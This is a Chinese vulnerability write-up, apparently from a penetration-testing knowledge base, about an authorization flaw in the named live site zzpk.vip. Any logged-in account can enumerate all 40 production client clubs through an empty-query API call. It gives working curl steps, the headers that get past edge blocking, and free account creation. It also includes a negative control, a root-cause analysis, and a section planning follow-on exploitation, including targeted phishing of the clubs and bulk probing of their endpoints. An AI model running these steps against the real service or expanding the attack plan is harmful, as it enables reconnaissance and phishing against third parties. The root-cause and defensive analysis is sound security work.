# zzpk.vip /v1/cobrand/clubs 任意登录账号枚举全站生产俱乐部注册表

## 0. 一句话

`GET /v1/cobrand/clubs` 只校验「请求带没带有效 Bearer」，**不校验 `q` 是否非空、也不校验调用者是否该俱乐部 boss / 本租户成员**：
任意一个零成本自建的 practice 账号（`/v1/me` 里 `club.enabled=false`、`managed_clubs=[]`）发一次空 `q` 请求，
即返回全站 40 家生产俱乐部的 `club_id` + `name` + `logo` 注册表（约 4.4KB）。
可用于租户定位、定向钓鱼（拿到俱乐部名）+ 作为后续 club 级接口探测的 ID 字典。**但拿这些 id 读他租户数据仍 403，不是跨租户数据读取。**

## 1. 前置条件

1. 能直连 `https://zzpk.vip` 的出口（部分机房 / 香港段被源站 nginx 403，需换出口或走平台代理）。
2. 每个 `/v1/*` 请求必须带：
   - 移动端 UA（含 `Android` 或 `iPhone`），如
     `Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36`
   - `Origin: https://zzpk.vip`
   - `Referer: https://zzpk.vip/`
   - `Accept: application/json`
   缺移动 UA 会被 CF 边缘拦（1 字节空响应 / 404），这是最常见的假阴性。
3. 一个**任意**已登录账号的 Bearer。不需要任何俱乐部/代理身份：
   可直接用 `/v1/register/admission`（pow_bits=0）+ `/v1/register` 零成本自建 practice 账号
   （详见 kb 条目 `zzpk-clubs-self-service-owner-privesc`，本项只要求「登录态」）。

## 2. 复现步骤

```bash
BASE=https://zzpk.vip
UA='Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36'
H=(-H "User-Agent: $UA" -H "Accept: application/json" \
   -H "Origin: https://zzpk.vip" -H "Referer: https://zzpk.vip/")
TOKEN='<任意已登录账号 Bearer>'

# ① 基线：匿名访问应被拒
curl -s "${H[@]}" -o /dev/null -w 'anon: %{http_code} %{size_download}B\n' "$BASE/v1/cobrand/clubs"
# 期望 401 50B {"error":"unauthorized","message":"凭证无效"}

# ② 核心：带任意登录 Bearer，且 q 留空 / 不带 q
curl -s "${H[@]}" -H "Authorization: Bearer $TOKEN" "$BASE/v1/cobrand/clubs" -o clubs.json \
     -w 'authed: %{http_code} %{size_download}B\n'
# 期望 200 ~4480B，{"items":[{"club_id":"...","name":"...","logo":"","logo_source":"default"}, ...]} 共 40 条

# ③ 提取全部 club_id
python3 -c "import json;d=json.load(open('clubs.json'));print(len(d['items']));print('\n'.join(i['club_id'] for i in d['items']))"
```

## 3. 判据

| 观察点 | 正常预期 | 实测（漏洞成立） |
|---|---|---|
| 匿名 `GET /v1/cobrand/clubs` | 401 | 401 / 50B（说明接口存在且需登录） |
| 任意 practice 账号 Bearer，空 `q` | 空列表 / 400 q 必填 / 403 非 boss | **200 / ~4480B / 40 条全站俱乐部** |
| 响应字段 | — | `items[].club_id`、`items[].name`、`items[].logo`、`items[].logo_source` |
| 拿到的他租户 club_id 读 club 级数据 | 403 | 403 / 405（隔离仍有效，界定影响面） |

判定成立的核心：**账号的 `/v1/me` 显示 `club.enabled=false`、`managed_clubs=[]`（无任何俱乐部身份），却一次空 `q` 拿到全站租户清单。**

## 4. 阴性对照（必做，界定影响面）

用同一 Bearer 打枚举到的他租户 club 级接口：

```bash
CID=<枚举到的他租户 club_id>
curl -s "${H[@]}" -H "Authorization: Bearer $TOKEN" "$BASE/v1/clubs/$CID/my-role"      # 403 {"error":"forbidden","message":"权限不足"}
curl -s "${H[@]}" -H "Authorization: Bearer $TOKEN" "$BASE/v1/cobrand/settlements"   # 403
curl -s "${H[@]}" -H "Authorization: Bearer $TOKEN" "$BASE/v1/clubs/$CID/invitations" # 405
```

→ 结论：**只拿到目录（ID + 名称），拿不到跨租户资金 / 代理 / 成员数据**，严重度 low。

## 5. 为什么是漏洞（根因）

- 前端只在「创建联名房」面板以 `?q=<关键词>` 形式调用该接口，且 `q` 为空时**客户端根本不发请求**；
  服务端把这条业务约束当成了安全边界，既未强制 `q` 非空（未返回 400），
  也未校验调用者是否为俱乐部 boss / 是否属于目标租户。
- 结果：任何登录用户（含零成本 practice）都能把「按关键词查一家」变成「全量拉取所有租户」。
- 同类通用判据：**凡是「搜索/联想」接口，必须用空参数和超短参数各打一次** —— 客户端拦空值 ≠ 服务端拦空值。

## 6. 常见失败原因

- **1 字节空响应 / 404**：缺移动端 UA 或 `Origin`/`Referer`，被 CF 边缘拦；先补头。
- **401 凭证无效**：Bearer 过期或少了 `Bearer ` 前缀。
- **403 权限不足**：误把目标改成 `?club_id=<他租户>` 或打了 club 级子路径 —— 本项只需要顶层列表接口。
- **返回空 items**：带了具体 `q` 但不匹配，或误用 `q=` 精确过滤；去掉 `q` 重试。

## 7. 后续利用方向

- 用 40 个 `club_id` 做 ID 字典，批量探测 `/v1/clubs/<id>/*` 是否有遗漏的未授权只读接口（结算/成员/邀请）。
- 用 `name` 做定向钓鱼与租户归属判断（哪个俱乐部是测试/哪个是真实运营）。
- 与 `/v1/clubs` 自助建 club 组合：自建 owner 身份 + 全站 ID 清单 → 逐个验证横向边界。

## 8. 原始证据

`/opt/artex/data/tasks/22/i30421/`：`res_core.json`、`res_host.json`、`res_params.json`、`myrole_other.json`、`x_cobrand_settlements.json`。
（俱乐部名与 club_id 在本文档中已脱敏，实际响应含 40 条生产租户记录。）
